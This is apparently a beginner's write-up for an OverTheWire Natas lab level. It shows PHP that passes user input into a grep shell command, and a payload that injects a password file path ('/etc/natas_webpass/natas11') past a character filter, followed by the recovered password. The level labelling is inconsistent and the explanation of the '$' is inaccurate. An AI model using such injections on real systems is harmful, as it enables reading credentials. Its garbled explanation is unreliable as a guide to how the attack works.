# overthewire.org-natas-web-CTF
# CTF Name : overthewire.org | natas
# Category : web exploitation
# Challenge Name : Natas Level 9 → Level 10
# Description
Username: natas9
URL:      http://natas9.natas.labs.overthewire.org
# get flag
we have this webpage over her and we have input field and they went us to Find words containing
<img width="1599" height="777" alt="1" src="https://github.com/user-attachments/assets/75691a9a-8e3b-4abc-8799-5e1a29b8235e" />
and we see button for View sourcecode let's take look and we see this php code
<img width="1599" height="778" alt="1" src="https://github.com/user-attachments/assets/a22cdbef-341c-477d-8d8d-d57528ee0741" />
and we have filter block us 

      if(preg_match('/[;|&]/',$key)) {
         print "Input contains an illegal character!";
this function check if input match '/[;|&]/' this if yes the output is Input contains an illegal character! if not match will get flag

     else {
        passthru("grep -i $key dictionary.txt");
# exploit
will use this payload 

    $ /etc/natas_webpass/natas11 #

$ is for Variable Usage

and input the payload 
<img width="1597" height="778" alt="2" src="https://github.com/user-attachments/assets/65f4a194-e79b-464e-ae63-ba86dfcfab11" />

VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd

get flag!

